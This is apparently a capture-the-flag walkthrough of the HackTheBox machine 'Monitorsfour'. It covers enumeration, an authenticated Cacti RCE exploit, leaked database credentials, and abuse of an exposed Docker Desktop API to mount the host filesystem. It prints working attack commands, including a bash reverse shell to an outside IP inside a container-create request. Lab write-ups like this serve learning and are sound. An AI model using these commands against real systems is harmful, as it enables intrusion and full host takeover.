---
title: "Hackthebox Monitorsfour Walkthrough"
description: "Hackthebox Monitorsfour Walkthrough"
date: 2026-11-19 21:48:52 +0530
categories: [Walkthrough]
tags: [hackthebox,Monitorsfour,Walkthrough,Linux]
image :
    path : /assets/img/monitorsfour/banner.png
---

- Monitorsfour is a Linux Medium Level Machine . a hidden cacti vhost is vulnerable to an authenticated RCE that drops me into a container as www-data , and from inside i reach the host's exposed Docker Desktop API , which i abuse to spin up a container that bind-mounts the host filesystem , giving me root on the host .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows nginx and WinRM , and the site redirects to `monitorsfour.htb` . vhost fuzzing reveals a `cacti` subdomain .

```
$ nmap -sC -sV -p- 10.129.28.160 --min-rate=5000 -oN monitor.nmap
80/tcp   open  http  nginx ( monitorsfour.htb )
5985/tcp open  http  Microsoft HTTPAPI

$ gobuster vhost -u http://monitorsfour.htb -w subdomains.txt --append-domain
cacti.monitorsfour.htb  Status: 302 [--> /cacti]
```

![](/assets/img/monitorsfour/20251207181930.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the cacti install is vulnerable to CVE-2025-24367 , an authenticated RCE . with the creds `marcus:wonderful1` the public exploit writes a PHP payload and calls back a shell .

```
$ python3 exploit.py -url http://cacti.monitorsfour.htb -u "marcus" -p "wonderful1" -i 10.10.16.247 -l 4444
[+] Login Successful!
[+] Hit timeout, looks good for shell, check your listener!
```

- that lands me as www-data inside a container , where marcus' home holds user.txt , and cacti's `config.php` leaks the database creds .

```
www-data@821fbd6a43fa:/home/marcus$ cat user.txt
$database_username = 'cactidbuser';
$database_password = '7pyrf6ly8qx4';
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `uname` shows a WSL2 Docker Desktop kernel , and the host exposes the Docker Engine API unauthenticated on `192.168.65.7:2375` ( CVE-2025-9074 ) . i can list its images and info straight from the container .

```
www-data@821fbd6a43fa:/tmp$ curl -s http://192.168.65.7:2375/info
"OperatingSystem":"Docker Desktop" ... "DockerRootDir":"/var/lib/docker"
```

- so i ask that API to create a new container from an existing image , bind-mounting the host's C drive into it , and run a reverse shell inside it .

```
curl -X POST -H "Content-Type: application/json" -d '{
 "Image":"docker_setup-nginx-php:latest",
 "Cmd":["bash","-c","bash -i >& /dev/tcp/10.10.16.247/4444 0>&1"],
 "HostConfig":{"Binds":["/mnt/host/c:/host_root"]}
}' http://192.168.65.7:2375/containers/create
curl -X POST -d '' http://192.168.65.7:2375/containers/$cid/start
```

- the new container runs with the host filesystem mounted at `/host_root` , which lets me read the administrator's flag off the host .

```
73f...  →  root.txt
```

- Monitorsfour done . an authenticated cacti RCE for a container foothold , the exposed Docker Desktop API on the host , and a bind-mounted container abused to read the host filesystem as root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
